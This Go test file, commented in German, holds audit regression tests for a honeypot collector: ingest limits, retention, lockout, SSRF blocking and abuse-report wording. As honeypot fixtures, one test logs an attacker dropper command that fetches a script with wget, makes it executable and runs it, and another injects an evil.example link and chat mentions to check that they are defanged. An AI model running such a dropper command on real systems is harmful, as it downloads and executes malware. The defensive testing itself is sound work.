package main

// Regressionstests zum fünften Audit (vor 1.0.0): Sicherheit des Hive und Richtigkeit der Zahlen.

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

func a5write(t *testing.T, h *Hive, evs ...*Event) {
	t.Helper()
	w, err := NewWriter(h.st, func(*Event) {})
	if err != nil {
		t.Fatal(err)
	}
	for i := 0; i < len(evs); i += 400 {
		if err := w.writeBatch(evs[i:min(i+400, len(evs))]); err != nil {
			t.Fatal(err)
		}
	}
}

func a5ev(ts time.Time, typ, svc, ip string, port int, data map[string]any) *Event {
	b, _ := json.Marshal(data)
	return &Event{TS: ts, Type: typ, Service: svc, SrcIP: ip, DstPort: port, Session: "s-" + ip, Sensor: "hp", Data: b}
}

func a5login(ts time.Time, svc, ip, user, pass string, port int) *Event {
	e := a5ev(ts, "login", svc, ip, port, nil)
	e.Username, e.Password = user, pass
	return e
}

func TestA5IngestLimit(t *testing.T) {
	h := testHive(t)
	h.auth = NewAuth(h.st, "tok", false)
	send := func(body string) int {
		w := httptest.NewRecorder()
		h.ingest(w, httptest.NewRequest("POST", "/api/ingest", strings.NewReader(body)))
		return w.Code
	}
	if c := send(`{"events":[` + strings.Repeat("{},", 2_000_000) + `{}]}`); c != 413 {
		t.Errorf("zwei Millionen Ereignisse: %d", c)
	}
	if c := send(`{"events":[` + strings.Repeat("{},", ingestMax-1) + `{}]}`); c != 200 {
		t.Errorf("volle Sendung: %d", c)
	}
	for _, s := range []string{`{"events":null}`, `{}`, `{"events":[]}`} {
		if c := send(s); c != 200 {
			t.Errorf("%s: %d", s, c)
		}
	}
	if c := send(`{"events":{"a":1}}`); c != 400 {
		t.Errorf("Objekt statt Liste: %d", c)
	}
}

func TestA5Retention(t *testing.T) {
	st, err := OpenStore(filepath.Join(t.TempDir(), "x.db"))
	if err != nil {
		t.Fatal(err)
	}
	defer st.db.Close()
	now := time.Now()
	tx, _ := st.db.Begin()
	for i := 0; i < 2000; i++ {
		tx.Exec(`INSERT INTO events(ts,sensor,service,type,src_ip,src_port,dst_port,session,username,password) VALUES(?,'s','ssh','command','1.2.3.4',1,22,'','','')`, now.UnixMilli())
	}
	for i := 0; i < 20000; i++ {
		tx.Exec(`INSERT INTO top_hourly(hour,field,key,label,n) VALUES(?,'cred',?,'',1)`, now.UnixMilli()/3600000-48, fmt.Sprintf("%0500d", i))
	}
	tx.Commit()
	r := st.Retention(RetentionPolicy{Days: 30, MaxDBBytes: 8 << 20})
	var ev int
	st.db.QueryRow(`SELECT COUNT(*) FROM events`).Scan(&ev)
	if _, used := st.Size(); ev != 2000 || used > 8<<20 {
		t.Errorf("Flut von Zugangsdaten verdrängt Ereignisse: %d übrig, %d MB, %+v", ev, used>>20, r)
	}
}

func TestA5TopCap(t *testing.T) {
	h := testHive(t)
	now := time.Now()
	var evs []*Event
	for i := 0; i < topKeysPerHour+500; i++ {
		evs = append(evs, a5login(now, "ssh", "93.184.216.40", "root", fmt.Sprint("p", i), 22))
	}
	evs = append(evs, a5login(now, "ssh", "93.184.216.40", "root", "p1", 22))
	a5write(t, h, evs...)
	var n, p1 int
	h.st.db.QueryRow(`SELECT COUNT(*) FROM top_hourly WHERE field = 'password'`).Scan(&n)
	h.st.db.QueryRow(`SELECT SUM(n) FROM top_hourly WHERE field = 'password' AND key = 'p1'`).Scan(&p1)
	if n > topKeysPerHour || p1 != 2 {
		t.Errorf("%d Zählzeilen, p1 = %d", n, p1)
	}
}

func TestA5OIDCLockout(t *testing.T) {
	h := testHive(t)
	h.auth = NewAuth(h.st, "tok", false)
	h.oidc = newOIDCState(h.st)
	h.auth.SetPassword("admin", "geheim-geheim")
	ui, _ := h.routes(false, "", http.NotFoundHandler())
	srv := uiGuard(ui, nil, func() []string { return nil })
	for i := 0; i < 15; i++ { // wie <img src=…> auf einer fremden Seite
		r := httptest.NewRequest("GET", "http://192.168.1.10:8088/api/oidc/callback", nil)
		r.RemoteAddr = "192.168.1.50:1"
		srv.ServeHTTP(httptest.NewRecorder(), r)
	}
	r := httptest.NewRequest("POST", "http://192.168.1.10:8088/api/login", strings.NewReader(`{"username":"admin","password":"geheim-geheim"}`))
	r.RemoteAddr = "192.168.1.50:2"
	r.Header.Set("X-Requested-With", "hivornet")
	w := httptest.NewRecorder()
	if srv.ServeHTTP(w, r); w.Code != 200 {
		t.Errorf("Admin ausgesperrt: %d %s", w.Code, w.Body.String())
	}
}

func TestA5EventData(t *testing.T) {
	for data, ok := range map[string]bool{
		`{"success":true,"input":"[[[{{\"\\"}`:     true,
		`{"success":false,"accepted":null}`:        true,
		`{"a":"` + strings.Repeat("[", 500) + `"}`: true,
		`{"success":"x"}`:                          false,
		`{"accepted":1}`:                           false,
		`[1]`:                                      false,
		`null`:                                     false,
		`{"x":` + strings.Repeat("[", 1100) + strings.Repeat("]", 1100) + `}`:    false,
		`{"x":` + strings.Repeat(`{"a":`, 40) + "1" + strings.Repeat("}", 41):    false,
		`{"x":` + strings.Repeat("[", 20) + strings.Repeat("]", 20) + `,"y":{}}`: true,
	} {
		e := &Event{TS: time.Now(), Type: "login", Service: "ssh", SrcIP: "203.0.113.7", Data: json.RawMessage(data)}
		if err := e.Sanitize(); err != nil {
			t.Fatal(err)
		}
		if (e.Data != nil) != ok {
			t.Errorf("%s: behalten = %v", clip(data, 60), e.Data != nil)
		}
	}
}

func TestA5QueryUTF8(t *testing.T) {
	parseQuery("cmd:*" + strings.Repeat("a", 198) + "äxx") // stürzte ab
}

func TestA5ReportDefang(t *testing.T) {
	c := NotifyConfig{Enabled: true, OnWarning: true, WebhookURL: "http://127.0.0.1:1", MaxPerHour: 5}
	n := NewNotifier(func() NotifyConfig { return c })
	n.Report("Wochenbericht", "Passwörter: <!channel> http://evil.example/x @everyone")
	if got := (<-n.ch).Text; strings.Contains(got, "<!") || strings.Contains(got, "http://") || strings.Contains(got, "@everyone") {
		t.Errorf("nicht entschärft: %q", got)
	}
}

func TestA5ExtrasRejected(t *testing.T) {
	h := testHive(t)
	h.extras.x.OwnIP.Names = []string{"hive.example.de"}
	w := httptest.NewRecorder()
	h.putExtras(w, httptest.NewRequest("PUT", "/api/extras", strings.NewReader(`{"own_ip":{"names":["zzz.example.org"]},"notify":{"max_per_hour":0}}`)))
	if got := h.Extras().OwnIP.Names; w.Code != 400 || !slices.Equal(got, []string{"hive.example.de"}) {
		t.Errorf("abgelehnte Eingabe wirkt: %d %v", w.Code, got)
	}
}

func TestA5FeedAborted(t *testing.T) {
	h := testHive(t)
	h.auth = NewAuth(h.st, "tok", false)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	h.feedList(ctx, h.feedConfig())
	if _, err := h.feedList(context.Background(), h.feedConfig()); err != nil {
		t.Errorf("Abbruch des ersten Abrufs trifft den nächsten: %v", err)
	}
}

func TestA5Heartbeat(t *testing.T) {
	h := testHive(t)
	h.auth = NewAuth(h.st, "tok", false)
	b := `{"sensor":"s","listeners":["` + strings.Repeat("x", 1<<19) + `"],"held_tarpits":[{"service":"` + strings.Repeat("y", 9000) + `"}]}`
	h.heartbeat(httptest.NewRecorder(), httptest.NewRequest("POST", "/", strings.NewReader(b)))
	for _, s := range h.sensors.All() {
		if len(s.Listeners) > 32<<10 || len(s.HeldTarpits) != 1 || len(s.HeldTarpits[0].Service) > 32 {
			t.Error("übergroßes Lebenszeichen behalten")
		}
	}
}

func TestA5OwnV6(t *testing.T) {
	h := testHive(t)
	h.saveOwnIP(ownIPState{Current: []string{"87.1.2.3", "2003:e5:1234:5600::88"}})
	own := h.ownAddrs()
	for ip, blocked := range map[string]bool{"2003:e5:1234:5600::88": true, "2003:e5:1234:5600::1": true, "2003:e5:1234:56ff::1": true,
		"87.1.2.3": true, "87.1.2.4": false, "2003:e5:1234:5700::1": false} {
		if got := newSafeFetcher(own, "x", 1).deny(netip.MustParseAddr(ip)) != ""; got != blocked {
			t.Errorf("%s: gesperrt = %v", ip, got)
		}
	}
	u, _ := url.Parse("http://[2003:e5:1234:5600::1]/")
	if fetchURLProblem(u, own) == "" {
		t.Error("Abruf ins eigene IPv6-Netz erlaubt")
	}
}

func TestA5Restore(t *testing.T) {
	p := filepath.Join(t.TempDir(), "r.db")
	st, err := OpenStore(p)
	if err != nil {
		t.Fatal(err)
	}
	NewAuth(st, "", false).CreateUser("admin", "geheim-geheim", "admin")
	st.db.Exec(`INSERT INTO auth_sessions(token,username,expires) VALUES('x','admin',9999999999)`)
	if err := checkRestoreDB(p); err != nil {
		t.Fatalf("gültige Sicherung: %v", err)
	}
	st.db.Close()
	if err := dropSessions(p); err != nil {
		t.Fatal(err)
	}
	if st, err = OpenStore(p); err != nil {
		t.Fatal(err)
	}
	n := -1
	if st.db.QueryRow(`SELECT COUNT(*) FROM auth_sessions`).Scan(&n); n != 0 {
		t.Error("fremde Sitzung bleibt")
	}
	st.db.Exec(`CREATE TRIGGER t1 AFTER UPDATE ON kv BEGIN DELETE FROM users; END`)
	if checkRestoreDB(p) == nil {
		t.Error("Trigger angenommen")
	}
	st.db.Close()
}

func TestA5StreamEnds(t *testing.T) {
	b := NewBroker()
	b.allowed = func(*http.Request) bool { return false }
	b.pingEvery = 10 * time.Millisecond
	done := make(chan struct{})
	go func() {
		b.ServeHTTP(httptest.NewRecorder(), httptest.NewRequest("GET", "/api/stream", nil))
		close(done)
	}()
	select {
	case <-done:
	case <-time.After(3 * time.Second):
		t.Error("Live-Ansicht überlebt die Abmeldung")
	}
}

// ---------- Zahlen und Meldungen ----------

func a5abuse(h *Hive) {
	h.extras.mu.Lock()
	h.extras.x.AbuseIPDBKey = "k"
	h.extras.x.AbuseReport = AbuseReportConfig{Enabled: true, DryRun: true, DailyLimit: 50, IntervalHours: 24, SkipScanners: true}
	h.extras.x.ReportDelayMin = 15
	h.extras.mu.Unlock()
}

func TestA5OwnIPNeverReported(t *testing.T) {
	h := testHive(t)
	h.saveOwnIP(ownIPState{Current: []string{"93.184.216.34"}})
	ts := time.Now().Add(-20 * time.Minute)
	a5write(t, h, a5login(ts, "ssh", "93.184.216.34", "root", "x", 22), a5login(ts, "ssh", "93.184.216.35", "root", "x", 22))
	a5abuse(h)
	h.abuseRound(context.Background())
	if len(h.abuse.log) != 1 || h.abuse.log[0].IP != "93.184.216.35" {
		t.Errorf("Protokoll: %+v", h.abuse.log)
	}
}

func TestA5LongAttackWhole(t *testing.T) {
	h := testHive(t)
	var evs []*Event
	for m := 20; m <= 320; m++ {
		evs = append(evs, a5login(time.Now().Add(-time.Duration(m)*time.Minute), "ssh", "93.184.216.40", "root", fmt.Sprint("p", m), 22))
	}
	a5write(t, h, evs...)
	a5abuse(h)
	h.abuseRound(context.Background())
	if len(h.abuse.log) != 1 || !strings.Contains(h.abuse.log[0].Comment, "301 login attempts") {
		t.Errorf("Protokoll: %+v", h.abuse.log)
	}
}

func TestA5DailyLimitOver200(t *testing.T) {
	h := testHive(t)
	r := &abuseReporter{st: h.st}
	for i := 0; i < 450; i++ {
		r.add(abuseLogEntry{Time: time.Now(), Status: "ok"})
	}
	r.add(abuseLogEntry{Time: time.Now(), Status: "error"})
	r2 := &abuseReporter{}
	r2.load(h.st)
	if n := r2.sentSince(time.Now().Add(-24*time.Hour), false); n != 450 {
		t.Errorf("gezählt: %d", n)
	}
}

func TestA5HonestComments(t *testing.T) {
	h := testHive(t)
	now := time.Now().Add(-20 * time.Minute)
	one := func(evs ...*Event) (*Attack, []int) {
		t.Helper()
		h := testHive(t)
		a5write(t, h, evs...)
		l, _, _ := h.loadAttacks(context.Background(), now.Add(-time.Hour), nil)
		if len(l) != 1 {
			t.Fatalf("%d Angriffe", len(l))
		}
		cats, _ := abuseVerdict(l[0], AbuseReportConfig{})
		return l[0], cats
	}
	_ = h
	ip := "93.184.218.2"
	evs := []*Event{a5login(now, "ssh", ip, "root", "x", 22)}
	for i := 0; i < 50; i++ {
		evs = append(evs, a5login(now, "snmp", ip, "", "public", 161))
	}
	a, cats := one(evs...)
	if c := abuseComment(a, nil); !strings.Contains(c, "1 login attempt") || strings.Contains(c, "Brute force") || !slices.Equal(cats, []int{catSSH}) {
		t.Errorf("SNMP mitgezählt: %v %s", cats, c)
	}
	if _, cats := one(a5ev(now, "login", "rdp", ip, 3389, map[string]any{"cookie": "mstshash=x"})); len(cats) != 0 {
		t.Errorf("RDP-Abtastung gemeldet: %v", cats)
	}
	if _, cats := one(a5login(now, "ftp", ip, "anonymous", "a@b", 21)); len(cats) != 0 {
		t.Errorf("anonymes FTP gemeldet: %v", cats)
	}
	ok := a5login(now, "mysql", ip, "root", "x", 3306)
	ok.Data = json.RawMessage(`{"success":true}`)
	a, _ = one(ok)
	if c := abuseComment(a, nil); strings.Contains(c, "shell") {
		t.Errorf("MySQL-Shell: %s", c)
	}
	a, _ = one(a5login(now, "ssh", ip, "root", "x", 22), a5ev(now, "command", "ssh", ip, 22, map[string]any{"input": "curl http://ifconfig.me/ip"}))
	if c := abuseComment(a, nil); strings.Contains(c, "Malware") || strings.Contains(c, "Tried to fetch") {
		t.Errorf("IP-Abfrage als Schadsoftware: %s", c)
	}
	a, _ = one(a5login(now, "ssh", ip, "root", "x", 22), a5ev(now, "command", "ssh", ip, 22, map[string]any{"input": "cd /tmp; wget http://45.9.148.1/x.sh; chmod +x x.sh; ./x.sh"}))
	if c := abuseComment(a, nil); !strings.Contains(c, "Malware download from hxxp://[ip]/x.sh") {
		t.Errorf("Dropper: %s", c)
	}
}

func TestA5BlocklistProtected(t *testing.T) {
	h := testHive(t)
	h.auth = NewAuth(h.st, "tok", false)
	h.saveOwnIP(ownIPState{Current: []string{"93.184.216.34"}})
	now := time.Now()
	a5write(t, h, a5ev(now, "connect", "dns", "93.184.216.50", 53, nil), a5login(now, "ssh", "8.8.8.8", "a", "b", 22),
		a5login(now, "ssh", "93.184.216.34", "a", "b", 22), a5login(now, "ssh", "93.184.216.51", "a", "b", 22))
	w := httptest.NewRecorder()
	h.blocklist(w, httptest.NewRequest("GET", "/x?range=7d", nil))
	if _, body, _ := strings.Cut(w.Body.String(), "\n"); body != "93.184.216.51\n" {
		t.Errorf("Liste: %q", w.Body.String())
	}
}

func TestA5DShield(t *testing.T) {
	h := testHive(t)
	now := time.Now()
	a5write(t, h, a5ev(now.Add(-5*time.Minute), "connect", "http", "93.184.216.61", 10250, nil), a5ev(now.Add(-30*time.Minute), "connect", "http", "93.184.216.62", 80, nil))
	c := DShieldConfig{Firewall: true}
	b, _ := h.dshieldCollect(context.Background(), c, 0, now.Add(-15*time.Minute))
	b2, _ := h.dshieldCollect(context.Background(), c, b.lastID, now.Add(time.Minute))
	all := append(b.firewall, b2.firewall...)
	if len(all) != 2 || all[0]["dport"] != "10250" {
		t.Errorf("gesendet: %v", all)
	}
}

func TestA5KPI(t *testing.T) {
	h := testHive(t)
	now := time.Now()
	var evs []*Event
	for m := 1; m < 72*60; m++ {
		evs = append(evs, a5ev(now.Add(-time.Duration(m)*time.Minute), "connect", "http", "198.51.100.7", 80, nil))
	}
	for i := 0; i < 40; i++ {
		evs = append(evs, a5ev(now, "request", "dns", "198.51.100.8", 53, map[string]any{"name": "x"}), a5login(now, "snmp", "198.51.100.8", "", "public", 161))
	}
	evs = append(evs, a5ev(now, "request", "http", "198.51.100.8", 80, map[string]any{"method": "GET", "path": "/"}))
	a5write(t, h, evs...)
	w := httptest.NewRecorder()
	h.series(w, httptest.NewRequest("GET", "/x?range=24h", nil))
	var out struct {
		Series       map[string][]int64
		Totals, Prev map[string]int64
	}
	json.Unmarshal(w.Body.Bytes(), &out)
	if s := out.Series["connect"]; len(s) != 24 || slices.Max(s) > 60 || out.Prev["connect"] != 24*60 || out.Totals["connect"] > 24*60 {
		t.Errorf("Verlauf %v, Summe %v, davor %v", s, out.Totals["connect"], out.Prev["connect"])
	}
	if out.Totals["request"] != 1 || out.Totals["login"] != 0 {
		t.Errorf("Web-Anfragen %d, Logins %d", out.Totals["request"], out.Totals["login"])
	}
	if sp := h.pastSpikes(context.Background(), now.Add(-24*time.Hour)); len(sp) != 0 {
		t.Errorf("gleichmäßige Last gilt als Spitze: %+v", sp)
	}
}

func TestA5WeeklyDST(t *testing.T) {
	h := testHive(t)
	loc, err := time.LoadLocation("Europe/Berlin")
	if err != nil {
		t.Skip(err)
	}
	for _, to := range []time.Time{time.Date(2026, 3, 30, 0, 0, 0, 0, loc), time.Date(2026, 10, 26, 0, 0, 0, 0, loc)} {
		if f := h.weeklyStats(context.Background(), to).From; f.Weekday() != time.Monday || f.Hour() != 0 {
			t.Errorf("Wochenbeginn %v", f)
		}
	}
}
